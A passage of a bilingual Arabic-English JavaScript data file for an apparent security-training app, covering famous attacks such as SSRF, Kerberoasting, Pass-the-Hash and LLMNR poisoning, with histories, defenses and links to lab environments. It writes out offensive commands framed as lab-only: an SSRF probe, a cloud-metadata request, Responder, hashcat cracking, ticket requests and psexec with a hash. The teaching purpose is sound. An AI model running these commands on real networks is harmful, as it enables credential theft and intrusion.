        'The story', 'An attacker abused SSRF in a web app to reach the cloud metadata service, leaking data of about 100 million bank customers.'],
      ['فكرة الهجوم', '', 'السيرفر نفسه بيطلب رابط المهاجم بيختاره، فيوصل لأماكن داخلية المتصفح ما يقدرش يوصلها',
        'The idea', 'The server itself requests a URL the attacker chooses, reaching internal places the browser cannot'],
      ['تجربة على تطبيق لاب', 'curl "http://{IP}/fetch?url=http://127.0.0.1/admin"',
        'على تطبيق لاب ضعيف بس؛ لو رجع محتوى داخلي يبقى SSRF شغال',
        'Test on a lab app', 'On a vulnerable lab app only; internal content coming back means SSRF works'],
      ['افحص ميتاداتا سيرفرك', 'curl http://169.254.169.254/latest/meta-data/',
        'على سيرفر سحابة بتاعك انت بس، عشان تعرف إيه المكشوف منه',
        'Check your server metadata', 'On your own cloud server only, to learn what it exposes'],
      ['الدفاع', '', 'قائمة بيضاء بالروابط المسموحة للسيرفر يطلبها، وامنع العناوين الداخلية، وفعّل IMDSv2 بتوكن',
        'Defense', 'Allowlist the URLs the server may fetch, block internal addresses, and enable IMDSv2 with tokens']
    ]],
    ['📧 ProxyLogon — اختراق Exchange (2021)', '📧 ProxyLogon — the Exchange hack (2021)', [
      ['القصة', '', 'سلسلة ثغرات في Microsoft Exchange خلت مهاجمين يدخلوا سيرفرات إيميل شركات وحكومات من غير باسورد ويزرعوا Webshell، واتضربت عشرات آلاف المنظمات.',
        'The story', 'A chain of Microsoft Exchange flaws let attackers into company and government mail servers with no password and plant webshells, hitting tens of thousands of organizations.'],
      ['فحص سيرفر اللاب', 'nmap -p 80,443 {IP}',
        'على سيرفر لاب بتاعك بس، اعرف إيه المعروض بره',
        'Scan the lab server', 'On your own lab server only, learn what is exposed'],
      ['ابحث عن الموديول', 'search proxylogon',
        'في Metasploit، وللتعلم على لاب Exchange مصاب بس',
        'Search for the module', 'In Metasploit, for learning on a vulnerable Exchange lab only'],
      ['علامة النجاح', '', 'دخول بصلاحيات عالية وزرع ملف على السيرفر من غير أي بيانات دخول',
        'Sign of success', 'High-privilege access and a planted file on the server with no credentials at all'],
      ['الدفاع', '', 'حدّث Exchange فورًا، وما تعرضش لوحة إدارته على النت، وراقب أي ملفات Webshell جديدة',
        'Defense', 'Patch Exchange immediately, never expose its admin panel to the internet, and watch for new webshell files']
    ]],
    ['📁 MOVEit — سرقة ملفات بالجملة (2023)', '📁 MOVEit — mass file theft (2023)', [
      ['القصة', '', 'ثغرة حقن SQL في أداة نقل ملفات مشهورة اسمها MOVEit استغلتها عصابة Clop كـZero-Day وسرقت ملفات آلاف المنظمات دفعة واحدة.',
        'The story', 'A SQL injection flaw in the popular MOVEit file-transfer tool was exploited by the Clop gang as a zero-day to steal files from thousands of organizations at once.'],
      ['فحص خدمة نقل الملفات', 'nmap -sV -p 443 {IP}',
        'على سيرفر لاب بتاعك بس، اعرف الخدمة وإصدارها',
        'Scan the file-transfer service', 'On your own lab server only, learn the service and its version'],
      ['الدرس', '', 'أداة واحدة مشهورة عند الكل هدف واحد بيفتح آلاف الضحايا مرة واحدة',
        'The lesson', 'One popular tool used by everyone is a single target that opens thousands of victims at once'],
      ['الدفاع', '', 'حدّث أدوات نقل الملفات فورًا، وقلل البيانات المتخزنة فيها، وراقب تسجيلات الدخول الغريبة',
        'Defense', 'Patch file-transfer tools immediately, store less data in them, and watch for strange logins']
    ]],
    ['🔵 BlueKeep — ثغرة RDP (2019)', '🔵 BlueKeep — the RDP flaw (2019)', [
      ['القصة', '', 'ثغرة في خدمة سطح المكتب البعيد RDP على ويندوز قديم، قابلة للانتشار زي الدودة من غير تفاعل مستخدم، والعالم خاف من WannaCry تانية.',
        'The story', 'A flaw in Remote Desktop on old Windows, wormable with no user interaction, and the world feared another WannaCry.'],
      ['فحص بورت RDP', 'nmap -p 3389 {IP}',
        'RDP مفتوح على النت دعوة مفتوحة للهجوم',
        'Scan the RDP port', 'RDP open to the internet is an open invitation to attack'],
      ['كشف الثغرة في اللاب', 'use auxiliary/scanner/rdp/cve_2019_0708_bluekeep',
        'وبعدين set RHOSTS {IP} ثم run، على ماشين ويندوز لاب بس',
        'Detect the flaw in the lab', 'Then set RHOSTS {IP} and run, on a Windows lab machine only'],
      ['علامة النجاح', '', 'تنفيذ كود على الجهاز من غير يوزر ولا باسورد ولا ما حد يلمس حاجة',
        'Sign of success', 'Code execution on the machine with no username, password, or anyone touching anything'],
      ['الدفاع', '', 'حدّث ويندوز، وفعّل NLA، وما تعرضش RDP على النت أبدًا واستخدم VPN',
        'Defense', 'Update Windows, enable NLA, never expose RDP to the internet, and use a VPN']
    ]],
    ['📡 LLMNR Poisoning بـResponder', '📡 LLMNR poisoning with Responder', [
      ['القصة', '', 'على شبكات ويندوز، لما جهاز يغلط في اسم ملف أو سيرفر بيصرخ على الشبكة يسأل مين ده، والمهاجم بيرد أنا ويجمع هاشات كلمات مرور.',
        'The story', 'On Windows networks, when a machine mistypes a name it shouts on the network asking who that is, and the attacker answers "me" and collects password hashes.'],
      ['تشغيل Responder في اللاب', 'sudo responder -I eth0',
        'على شبكة لابك انت بس؛ هيجمع هاشات الأجهزة اللي بتسأل عن أسماء غلط',
        'Run Responder in the lab', 'On your own lab network only; it collects hashes from machines asking for wrong names'],
      ['كسر هاش متجمع', 'hashcat -m 5600 hash.txt passwords.txt',
        'الوضع 5600 لهاشات NetNTLMv2 اللي Responder بيجمعها',
        'Crack a collected hash', 'Mode 5600 is for the NetNTLMv2 hashes Responder collects'],
      ['علامة النجاح', '', 'هاش كلمة مرور يوزر حقيقي يظهر عندك من غير ما تخترق جهازه أصلًا',
        'Sign of success', 'A real user password hash appears for you without hacking their machine at all'],
      ['الدفاع', '', 'اقفل LLMNR وNBT-NS في الشبكة، وفعّل توقيع SMB، وكلمات مرور طويلة ما بتتكسرش',
        'Defense', 'Disable LLMNR and NBT-NS on the network, enable SMB signing, and use long passwords that do not crack']
    ]],
    ['📶 Evil Twin وKRACK — هجمات الواي فاي', '📶 Evil Twin and KRACK — Wi-Fi attacks', [
      ['القصة', '', 'KRACK في 2017 كسرت تشفير WPA2 على أجهزة كتير، وEvil Twin أبسط وأخطر عمليًا: شبكة مزيفة بنفس اسم الحقيقية بتجمع باسوردات الناس.',
        'The story', 'KRACK in 2017 broke WPA2 encryption on many devices, and Evil Twin is simpler and more practical: a fake network with the real name collects people passwords.'],
      ['شوف الشبكات حواليك', 'sudo iwlist wlan0 scan | grep ESSID',
        'على جهازك؛ شبكتين بنفس الاسم بالظبط علامة خطر',
        'See networks around you', 'On your machine; two networks with the exact same name is a danger sign'],
      ['اعرف مين على شبكتك', 'nmap -sn 192.168.1.0/24',
        'على شبكتك انت بس، أجهزة غريبة يعني حد داخل معاك',
        'Know who is on your network', 'On your own network only; strange devices mean someone is in with you'],
      ['علامة النجاح', '', 'أجهزة بتتصل بالشبكة المزيفة وترافيكها بيعدي على المهاجم',
        'Sign of success', 'Devices connect to the fake network and their traffic passes through the attacker'],
      ['الدفاع', '', 'حدّث أجهزتك، واستخدم WPA3، وما تدخلش باسوردك في صفحة دخول واي فاي غريبة',
        'Defense', 'Update your devices, use WPA3, and never type your password into a strange Wi-Fi login page']
    ]],
    ['🎟️ Kerberoasting — سرقة تذاكر Kerberos', '🎟️ Kerberoasting — stealing Kerberos tickets', [
      ['القصة', '', 'في Active Directory أي يوزر عادي يقدر يطلب تذكرة خدمة مشفرة بكلمة مرور حساب الخدمة ويكسرها أوفلاين، وحسابات خدمة بباسوردات ضعيفة وقعت شركات كاملة.',
        'The story', 'In Active Directory any normal user can request a service ticket encrypted with the service account password and crack it offline; weak service passwords have dropped whole companies.'],
      ['طلب تذاكر الخدمات في اللاب', 'impacket-GetUserSPNs lab.local/user:pass -dc-ip {IP} -request',
        'على دومين لاب بتاعك انت بس',
        'Request service tickets in the lab', 'On your own lab domain only'],
      ['كسر التذكرة', 'hashcat -m 13100 ticket.txt passwords.txt',
        'الوضع 13100 لتذاكر Kerberos من نوع TGS',
        'Crack the ticket', 'Mode 13100 is for Kerberos TGS tickets'],
      ['علامة النجاح', '', 'كلمة مرور حساب خدمة بصلاحيات عالية تتكسر من غير ما حد يحس',
        'Sign of success', 'A high-privilege service account password cracks with nobody noticing'],
      ['الدفاع', '', 'كلمات مرور حسابات خدمة طويلة جدًا وعشوائية أو gMSA، وراقب طلبات التذاكر الشاذة',
        'Defense', 'Very long random service passwords or gMSA accounts, and watch for abnormal ticket requests']
    ]],
    ['👻 Pass-the-Hash — الدخول بالهاش', '👻 Pass-the-Hash — logging in with the hash', [
      ['القصة', '', 'ويندوز بيقبل الهاش نفسه كإثبات هوية في بروتوكولات قديمة، فالمهاجم مش محتاج يعرف كلمة المرور أصلًا؛ هاش مسروق يساوي دخول.',
        'The story', 'Windows accepts the hash itself as proof of identity in legacy protocols, so the attacker never needs the password; a stolen hash equals a login.'],
      ['الدخول بالهاش في اللاب', 'impacket-psexec -hashes :HASH administrator@{IP}',
        'على ماشين ويندوز لاب بس، وحط الهاش اللي جبته من لابك مكان HASH',
        'Log in with the hash in the lab', 'On a Windows lab machine only, putting the hash from your lab in place of HASH'],
      ['علامة النجاح', '', 'جلسة أدمن على جهاز تاني من غير ما تعرف كلمة مرور صاحبه',
        'Sign of success', 'An admin session on another machine without knowing its owner password'],
      ['الدفاع', '', 'قلل NTLM على قد ما تقدر، وفعّل LSA Protection، وما تخليش حسابات الأدمن تدخل على أجهزة عادية',
        'Defense', 'Reduce NTLM as much as possible, enable LSA Protection, and keep admin accounts off ordinary machines']
    ]],
    ['🧦 Credential Stuffing — إعادة استخدام المسرب', '🧦 Credential Stuffing — reusing leaked logins', [
      ['القصة', '', 'بيانات مليارات الحسابات المسربة بتتجرب تلقائيًا على مواقع تانية لأن الناس بتكرر نفس كلمة المرور، وبيها اتاخدت حسابات بنوك ومتاجر كتير.',
        'The story', 'Billions of leaked accounts are tried automatically on other sites because people reuse the same password, taking over many bank and shop accounts.'],
      ['الدرس', '', 'كلمة مرورك المسربة من موقع صغير ممكن تفتح إيميلك وبنكك لو مكررها',
        'The lesson', 'Your password leaked from a small site can open your email and bank if you reuse it'],
      ['افحص تسريب إيميلك', 'https://haveibeenpwned.com',
        'خدمة معروفة تقولك بياناتك ظهرت في تسريبات ولا لأ',
        'Check if your email leaked', 'A well-known service that tells you whether your data appeared in breaches'],
      ['الدفاع', '', 'كلمة مرور مختلفة لكل موقع بمدير كلمات مرور، وتحقق بخطوتين في كل حتة',
        'Defense', 'A different password for every site with a password manager, and two-factor everywhere']
    ]],
    ['🖨️ PrintNightmare — ثغرة الطباعة (2021)', '🖨️ PrintNightmare — the print flaw (2021)', [
      ['القصة', '', 'ثغرة في خدمة طباعة ويندوز خلت أي يوزر عادي ينفذ كود كـSYSTEM ويتحكم في سيرفرات ودومينات كاملة.',
        'The story', 'A flaw in the Windows print service let any normal user run code as SYSTEM and take over servers and whole domains.'],
      ['فحص بورتات السيرفر', 'nmap -p 445 {IP}',
        'خدمة الطباعة بتتكلم عن طريق SMB على بورت 445',
        'Scan the server ports', 'The print service talks over SMB on port 445'],
      ['ابحث عن الموديول', 'search printnightmare',
        'في Metasploit، وعلى لاب ويندوز بتاعك بس',
        'Search for the module', 'In Metasploit, on your own Windows lab only'],
      ['علامة النجاح', '', 'يوزر عادي يبقى SYSTEM، أعلى صلاحية على السيرفر',
        'Sign of success', 'A normal user becomes SYSTEM, the highest privilege on the server'],
      ['الدفاع', '', 'حدّث ويندوز، واقفل خدمة الطباعة على السيرفرات اللي مش محتاجاها، وقيّد تثبيت تعريفات الطابعات',
        'Defense', 'Update Windows, disable the print service on servers that do not need it, and restrict printer driver installs']
    ]],
    ['🪱 Morris Worm — أول دودة (1988)', '🪱 Morris Worm — the first worm (1988)', [
      ['القصة', '', 'أول دودة نت مشهورة: طالب كتبها عشان يقيس حجم النت، فانتشرت أسرع ما توقع وعطلت حوالي عُشر أجهزة النت وقتها.',
        'The story', 'The first famous internet worm: a student wrote it to measure the internet, it spread faster than he expected and knocked out about a tenth of the internet at the time.'],
      ['الدرس', '', 'كود من غير فرامل بينتشر أسرع ما صاحبه يتخيل، حتى من غير نية أذى',
        'The lesson', 'Code with no brakes spreads faster than its author imagines, even with no intent to harm'],
      ['اتصالاتك الحالية', 'ss -tan | head',
        'راقب اتصالات غريبة طالعة من جهازك، أول علامة على انتشار',
        'Your current connections', 'Watch for strange connections leaving your machine, the first sign of spreading'],
      ['الدفاع', '', 'حدّث الخدمات، واقفل اللي مش محتاجه، وراقب أي انتشار غير طبيعي على الشبكة',
        'Defense', 'Update services, close what you do not need, and watch for abnormal spreading on the network']
    ]],
    ['🦠 NotPetya — التدمير المتنكر (2017)', '🦠 NotPetya — destruction in disguise (2017)', [
      ['القصة', '', 'مالوير متنكر في فدية ضرب أوكرانيا وانتشر عالميًا من تحديث برنامج محاسبة مخترق، وخساير شركات عملاقة وصلت لمئات الملايين.',
        'The story', 'Malware disguised as ransomware hit Ukraine and spread worldwide from a hacked accounting software update, costing giant companies hundreds of millions.'],
      ['الدرس', '', 'ما كانش هدفه الفدية أصلًا، كان تدمير البيانات نهائيًا من غير رجوع',
        'The lesson', 'Its goal was never the ransom; it was destroying data permanently with no way back'],
      ['افحص ملف مشبوه', 'file setup.exe',
        'اعرف نوع أي ملف قبل ما تشغله، الامتداد ممكن يكذب',
        'Inspect a suspicious file', 'Know any file type before running it; extensions can lie'],
      ['الدفاع', '', 'نسخ احتياطية معزولة ومجربة فعلًا، وتقسيم الشبكة عشان الانتشار يقف عند حده',
        'Defense', 'Isolated, truly tested backups, and network segmentation so spreading stops at its boundary']
    ]],
    ['🧩 XZ Utils Backdoor (2024)', '🧩 XZ Utils Backdoor (2024)', [
      ['القصة', '', 'مهاجم صبر سنين وبنى ثقة في مشروع مفتوح المصدر لحد ما زرع باب خلفي في مكتبة ضغط موجودة في لينكس كله تقريبًا، واكتشف بالصدفة قبل ما ينتشر.',
        'The story', 'An attacker spent years building trust in an open-source project until planting a backdoor in a compression library present in almost all of Linux, caught by chance before it spread.'],
      ['إصدار XZ عندك', 'xz --version',
        'الإصدارات المصابة كانت 5.6.0 و5.6.1',
        'Your XZ version', 'The backdoored versions were 5.6.0 and 5.6.1'],
      ['دور على المكتبة', 'ldconfig -p | grep liblzma',
        'تعرف المكتبة موجودة عندك ومربوطة بإيه',
        'Find the library', 'Learn whether the library exists on your system and what links to it'],
      ['علامة النجاح', '', 'باب خلفي في خدمة SSH نفسها كان هيدي دخول عن بعد لأجهزة كتير جدًا',
        'Sign of success', 'A backdoor inside SSH itself would have given remote access to very many machines'],
      ['الدفاع', '', 'حدّث من توزيعتك الرسمية بس، وانتبه لمين بيصون المكتبات اللي معتمد عليها',
        'Defense', 'Update only from your official distribution, and pay attention to who maintains the libraries you depend on']
    ]],
    ['📱 SIM Swap — سرقة رقم الموبايل', '📱 SIM Swap — stealing your mobile number', [
      ['القصة', '', 'مهاجم بيقنع شركة الاتصالات تنقل رقمك لشريحته، فيستقبل أكواد التحقق ويفتح حساباتك وبنكك، وبيها اتسرقت ملايين من حسابات عملات رقمية.',
        'The story', 'An attacker convinces the carrier to move your number to their SIM, receives your verification codes, and opens your accounts and bank; millions were stolen from crypto accounts this way.'],
      ['الدرس', '', 'رقم الموبايل مش إثبات هوية قوي، وأكواد الرسائل النصية أضعف تحقق بخطوتين',
        'The lesson', 'A mobile number is not strong identity proof, and SMS codes are the weakest two-factor'],
      ['علامة النجاح', '', 'شبكة موبايلك تقطع فجأة من غير سبب، وأكواد التحقق بتروح لغيرك',
        'Sign of success', 'Your mobile signal suddenly dies for no reason, and verification codes go to someone else'],
      ['احفظ رقم IMEI جهازك', '*#06#',
        'اكتبه في لوحة اتصال موبايلك واحفظ الرقم عندك، بيحتاجه البلاغ لو الشريحة أو الجهاز اتسرق',
        'Save your device IMEI', 'Dial it on your phone and keep the number; a police/carrier report needs it if the SIM or device is stolen'],
      ['الدفاع', '', 'حط PIN على حسابك عند شركة الاتصالات، واستخدم تطبيق تحقق أو مفتاح أمان بدل الرسائل النصية',
        'Defense', 'Put a PIN on your carrier account, and use an authenticator app or security key instead of SMS']
    ]]
  ];
  NEW_FAMOUS_ATTACKS.forEach(function (atk) {
    registerExtra(atk[0], '', atk[1], '');
    FAMOUS_ATTACKS.push({
      title: atk[0],
      steps: atk[2].map(function (st) {
        registerExtra(st[0], st[2], st[3], st[4]);
        return [st[0], st[1], st[2]];
      })
    });
  });

  /* Canonical order: intro first, then categories in order, attacks in
     their category order. Unknown sections keep their place at the end. */
  var famousRank = { '📘 قبل ما تبدأ': 0 };
  var rank = 1;
  FAMOUS_CATEGORIES.forEach(function (c) {
    c.attacks.forEach(function (t) { famousRank[t] = rank++; });
  });
  FAMOUS_ATTACKS.sort(function (a, b) {
    var ra = famousRank[a.title] == null ? 999 : famousRank[a.title];
    var rb = famousRank[b.title] == null ? 999 : famousRank[b.title];
    return ra - rb;
  });

  /* ---------- v2.11.0: lab map + official download/room/report link
     for every famous attack. Rendered as a card under the section head,
     NOT as a stored step, so progress (168 steps), done flags, notes,
     custom steps and machine order are untouched. Every Arabic string
     is registered with full English; links are official/legal only and
     were opened and verified before inclusion. Lab targets only. */
  var FAMOUS_LAB_MAP = {};
  function labMap(title, type, difficulty, lab, labEn, machines, machinesEn,
      network, networkEn, safety, safetyEn, dlName, dlNameEn, dlSize, dlSizeEn,
      dlRun, dlRunEn, url, kind) {
    registerExtra(lab, machines, labEn, machinesEn);
    registerExtra(network, safety, networkEn, safetyEn);
    registerExtra(dlName, dlSize, dlNameEn, dlSizeEn);
    registerExtra(dlRun, '', dlRunEn, '');
    FAMOUS_LAB_MAP[title] = {
      type: type, difficulty: difficulty, lab: lab, labEn: labEn,
      machines: machines, machinesEn: machinesEn, network: network,
      networkEn: networkEn, safety: safety, safetyEn: safetyEn,
      download: { name: dlName, nameEn: dlNameEn, size: dlSize,
        sizeEn: dlSizeEn, run: dlRun, runEn: dlRunEn, url: url, kind: kind }
    };
  }
  [
    ['🧪 هتنفذها على إيه؟', '🧪 What will you run it on?'],
    ['نوع اللاب', 'Lab type'], ['الماشينز', 'Machines'],
    ['الشبكة', 'Network'], ['نوع التنفيذ', 'Execution type'],
    ['الصعوبة', 'Difficulty'], ['ملحوظة أمان', 'Safety note'],
    ['✅ تنفيذ عملي في لابك', '✅ Hands-on in your own lab'],
    ['🎓 Room أو منصة مصرح بيها', '🎓 Authorized room / platform'],
    ['🛑 محاكاة ودراسة بس (ما يتنفذش بجد)', '🛑 Simulation and study only (never for real)'],
    ['مبتدئ', 'Beginner'], ['متوسط', 'Intermediate'], ['متقدم', 'Advanced'],
    ['⬇️ نزّل ماشين/لاب الهجوم', '⬇️ Download the attack machine/lab'],
    ['🎓 افتح الـRoom الجاهزة', '🎓 Open the ready-made room'],
    ['📄 افتح التقرير/الدراسة الرسمية', '📄 Open the official report/study'],
    ['🔧 نزّل الأداة الرسمية', '🔧 Download the official tool']
  ].forEach(function (p) { registerExtra(p[0], '', p[1], ''); });

  var LM_DVWA = 'https://github.com/digininja/DVWA';
  var LM_JUICE = 'https://github.com/juice-shop/juice-shop';
  var LM_VULHUB = 'https://github.com/vulhub/vulhub';
  var LM_META = 'https://docs.rapid7.com/metasploit/metasploitable-2/';
  var LM_GOAD = 'https://github.com/Orange-Cyberdefense/GOAD';
  var LM_NET_LOCAL = ['محلي على جهازك بس (localhost)، ما تعرضوش على الإنترنت، وخد Snapshot أو نسخة قبل ما تبدأ',
    'Local on your machine only (localhost), never expose it to the internet, snapshot/backup before you start'];
  var LM_NET_ISO = ['شبكة Host-Only أو Internal معزولة بين ماشينزك بس، وSnapshot قبل التنفيذ',
    'Isolated Host-Only or Internal network between your machines only, snapshot before running'];
  var LM_NET_ROOM = ['جوه المنصة المصرح بيها بس، الماشين جاهزة ومعزولة هناك',
    'Inside the authorized platform only; the machine is ready and isolated there'];
  var LM_NET_SIM = ['مفيش شبكة ولا تنفيذ، قراءة وتحليل وكشف بس',
    'No network and no execution; reading, analysis and detection only'];
  var LM_SIZE_DOCKER = ['الحجم بيختلف، وصور Docker بتتنزل أول تشغيل',
    'Size varies; Docker images download on first run'];
  var LM_SIZE_META = ['حوالي 800 ميجا مضغوطة', 'About 800 MB compressed'];
  var LM_SIZE_GOAD = ['عدة جيجا وبيختلف حسب اللاب، وMINILAB هو الأخف',
    'Several GB depending on the lab; MINILAB is the lightest'];
  var LM_SIZE_NONE = ['مفيش تنزيل', 'No download'];
  var LM_RUN_META = ['VM: فك الضغط وشغّلها في VirtualBox أو VMware على شبكة معزولة',
    'VM: unzip and run it in VirtualBox or VMware on an isolated network'];
  var LM_RUN_GOAD = ['VMs: انسخ الريبو واتبع تعليمات التثبيت الرسمية، وابدأ بـMINILAB لو جهازك على قده',
    'VMs: clone the repo and follow the official install guide; start with MINILAB on a modest PC'];
  var LM_NO_DIRECT = ['مفيش تنزيل مباشر شرعي، نفذها في Room جاهزة',
    'No legal direct download; run it in a ready-made room'];
  var LM_SIM_ONLY = ['محاكاة ودراسة بس — مفيش ماشين تنزلها',
    'Simulation and study only — there is no machine to download'];

  labMap('💉 SQL Injection — حقن قواعد البيانات', 'practical', 'مبتدئ',
    'DVWA محلي بمستوى أمان منخفض', 'Local DVWA on low security level',
    'المهاجم: متصفحك أو Kali + Burp، والهدف: DVWA على جهازك',
    'Attacker: your browser or Kali + Burp; target: DVWA on your machine',
    LM_NET_LOCAL[0], LM_NET_LOCAL[1],
    'على قاعدة بيانات اللاب بس، ما تجربش على أي موقع حقيقي',
    'Only against the lab database; never try it on a real site',
    'DVWA من GitHub الرسمي', 'DVWA from the official GitHub',
    LM_SIZE_DOCKER[0], LM_SIZE_DOCKER[1],
    'Docker: انسخ الريبو وشغّل docker compose up -d وبعدين افتح localhost:4280',
    'Docker: clone the repo, run docker compose up -d, then open localhost:4280',
    LM_DVWA, 'download');
  labMap('🚨 XSS — حقن سكربت في المتصفح', 'practical', 'مبتدئ',
    'OWASP Juice Shop محلي بحساب تجريبي من عندك', 'Local OWASP Juice Shop with your own test account',
    'المهاجم: متصفحك، والهدف: Juice Shop على جهازك، والضحية حساب تجريبي تاني بتاعك',
    'Attacker: your browser; target: Juice Shop on your machine; victim: another test account of yours',
    LM_NET_LOCAL[0], LM_NET_LOCAL[1],
    'ما تحقنش سكربت في أي موقع حقيقي ولا تبعته لحد',
    'Never inject a script into a real site or send it to anyone',
    'OWASP Juice Shop من GitHub الرسمي', 'OWASP Juice Shop from the official GitHub',
    LM_SIZE_DOCKER[0], LM_SIZE_DOCKER[1],
    'Docker: docker run --rm -p 127.0.0.1:3000:3000 bkimminich/juice-shop',
    'Docker: docker run --rm -p 127.0.0.1:3000:3000 bkimminich/juice-shop',
    LM_JUICE, 'download');
  labMap('☕ Log4Shell (2021)', 'practical', 'متوسط',
    'Docker معزول بنسخة Log4j ضعيفة من Vulhub', 'Isolated Docker with a vulnerable Log4j from Vulhub',
    'المهاجم: Kali، والهدف: كونتينر Vulhub log4j/CVE-2021-44228',
    'Attacker: Kali; target: the Vulhub log4j/CVE-2021-44228 container',
    LM_NET_LOCAL[0], LM_NET_LOCAL[1],
    'الكونتينر ضعيف قصدًا، اقفله واشيله بعد ما تخلص وما تعرضوش بره جهازك',
    'The container is intentionally vulnerable; stop and remove it afterwards and never expose it',
    'Vulhub الرسمي، فولدر log4j/CVE-2021-44228', 'Official Vulhub, folder log4j/CVE-2021-44228',
    LM_SIZE_DOCKER[0], LM_SIZE_DOCKER[1],
    'Docker: انسخ Vulhub وادخل الفولدر وشغّل docker compose up -d',
    'Docker: clone Vulhub, enter the folder, run docker compose up -d',
    LM_VULHUB, 'download');
  labMap('🏛️ Apache Struts وحادثة Equifax (2017)', 'practical', 'متوسط',
    'Docker معزول بنسخة Struts2 ضعيفة من Vulhub', 'Isolated Docker with a vulnerable Struts2 from Vulhub',
    'المهاجم: Kali، والهدف: كونتينر Vulhub struts2/CVE-2017-5638',
    'Attacker: Kali; target: the Vulhub struts2/CVE-2017-5638 container',
    LM_NET_LOCAL[0], LM_NET_LOCAL[1],
    'دي نفس فكرة ثغرة Equifax، بس التنفيذ على الكونتينر بتاعك بس',
    'Same idea as the Equifax flaw, but execution only on your own container',
    'Vulhub الرسمي، فولدر struts2/CVE-2017-5638', 'Official Vulhub, folder struts2/CVE-2017-5638',
    LM_SIZE_DOCKER[0], LM_SIZE_DOCKER[1],
    'Docker: انسخ Vulhub وادخل الفولدر وشغّل docker compose up -d',
    'Docker: clone Vulhub, enter the folder, run docker compose up -d',
    LM_VULHUB, 'download');
  labMap('☁️ SSRF وحادثة Capital One (2019)', 'room', 'متوسط',
    'Room مصرح بيها في PortSwigger Web Security Academy، قسم SSRF، أو تطبيق ضعيف محلي + Metadata وهمي من عندك',
    'Authorized PortSwigger Web Security Academy room, SSRF section, or a local vulnerable app plus your own fake metadata service',
    'المهاجم: متصفحك + Burp، والهدف: لاب المنصة الجاهز',
    'Attacker: your browser + Burp; target: the platform ready-made lab',
    LM_NET_ROOM[0], LM_NET_ROOM[1],
    'أوعى توجه طلبات لخدمة Metadata حقيقية على AWS أو أي سحابة مش بتاعتك',
    'Never point requests at a real cloud metadata service that is not yours',
    LM_NO_DIRECT[0] + ': PortSwigger Academy', LM_NO_DIRECT[1] + ': PortSwigger Academy',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'Room: افتح صفحة كل اللابات وادخل قسم Server-side request forgery (SSRF)',
    'Room: open the all-labs page and enter the Server-side request forgery (SSRF) section',
    'https://portswigger.net/web-security/all-labs', 'room');
  labMap('📤 رفع Webshell', 'practical', 'مبتدئ',
    'DVWA محلي، قسم File Upload', 'Local DVWA, File Upload section',
    'المهاجم: متصفحك أو Kali، والهدف: DVWA على جهازك',
    'Attacker: your browser or Kali; target: DVWA on your machine',
    LM_NET_LOCAL[0], LM_NET_LOCAL[1],
    'الشل اللي هترفعه يفضل جوه اللاب ويتمسح بعد ما تخلص',
    'The shell you upload stays inside the lab and gets deleted afterwards',
    'DVWA من GitHub الرسمي', 'DVWA from the official GitHub',
    LM_SIZE_DOCKER[0], LM_SIZE_DOCKER[1],
    'Docker: انسخ الريبو وشغّل docker compose up -d وبعدين افتح localhost:4280',
    'Docker: clone the repo, run docker compose up -d, then open localhost:4280',
    LM_DVWA, 'download');
  labMap('🗂️ Directory Traversal وLFI', 'practical', 'مبتدئ',
    'DVWA محلي، قسم File Inclusion', 'Local DVWA, File Inclusion section',
    'المهاجم: متصفحك، والهدف: DVWA على جهازك',
    'Attacker: your browser; target: DVWA on your machine',
    LM_NET_LOCAL[0], LM_NET_LOCAL[1],
    'اقرأ ملفات اللاب بس، ما تحاولش توصل لملفات أي سيرفر حقيقي',
    'Read lab files only; never try to reach files on a real server',
    'DVWA من GitHub الرسمي', 'DVWA from the official GitHub',
    LM_SIZE_DOCKER[0], LM_SIZE_DOCKER[1],
    'Docker: انسخ الريبو وشغّل docker compose up -d وبعدين افتح localhost:4280',
    'Docker: clone the repo, run docker compose up -d, then open localhost:4280',
    LM_DVWA, 'download');
  labMap('📧 ProxyLogon — اختراق Exchange (2021)', 'room', 'متقدم',
    'Room جاهزة على TryHackMe لكشف الويب شل، لأن Exchange الحقيقي مرخص وتقيل ومفيش نسخة ضعيفة شرعية سهلة',
    'Ready-made TryHackMe room on web shell detection, because real Exchange is licensed and heavy with no easy legal vulnerable copy',
    'المهاجم: AttackBox بتاع المنصة، والهدف: ماشين الـRoom الجاهزة',
    'Attacker: the platform AttackBox; target: the ready-made room machine',
    LM_NET_ROOM[0], LM_NET_ROOM[1],
    'الـRoom دي تركيزها الكشف والتحليل، وهي الطريق الشرعي بدل تنزيل Exchange مقرصن',
    'This room focuses on detection and analysis; it is the legal path instead of a pirated Exchange download',
    LM_NO_DIRECT[0] + ': TryHackMe Detecting Web Shells', LM_NO_DIRECT[1] + ': TryHackMe Detecting Web Shells',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'Room: افتح اللينك وابدأ الـRoom من المتصفح',
    'Room: open the link and start the room in your browser',
    'https://tryhackme.com/room/detectingwebshells', 'room');
  labMap('📁 MOVEit — سرقة ملفات بالجملة (2023)', 'room', 'متقدم',
    'Room جاهزة على Hack The Box، Sherlock اسمها i-like-to، تحقيق في سيرفر MOVEit مخترق',
    'Ready-made Hack The Box room, the i-like-to Sherlock, investigating a compromised MOVEit server',
    'المحقق: جهازك أو ماشين المنصة، والهدف: ملفات التحقيق الجاهزة في الـSherlock',
    'Investigator: your machine or the platform machine; target: the ready-made Sherlock artifacts',
    LM_NET_ROOM[0], LM_NET_ROOM[1],
    'دي دراسة تحقيق وكشف، مش تنفيذ على سيرفر MOVEit حقيقي',
    'This is investigation and detection study, not execution on a real MOVEit server',
    LM_NO_DIRECT[0] + ': Hack The Box Sherlock i-like-to، دور عليها جوه المنصة',
    LM_NO_DIRECT[1] + ': Hack The Box Sherlock i-like-to, search for it inside the platform',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'Room: افتح Hack The Box ودور على Sherlock باسم i-like-to',
    'Room: open Hack The Box and search for the Sherlock named i-like-to',
    'https://www.hackthebox.com/', 'room');
  labMap('🪟 EternalBlue وWannaCry (2017)', 'room', 'مبتدئ',
    'Room جاهزة على TryHackMe اسمها Blue، ويندوز ضعيف جاهز هناك',
    'Ready-made TryHackMe room called Blue, with a vulnerable Windows ready there',
    'المهاجم: AttackBox أو Kali بتاعتك، والهدف: ماشين Blue في الـRoom',
    'Attacker: AttackBox or your Kali; target: the Blue machine in the room',
    LM_NET_ROOM[0], LM_NET_ROOM[1],
    'ما تنزلش ISO ويندوز قديم من مواقع مجهولة، الـRoom هي الطريق الشرعي',
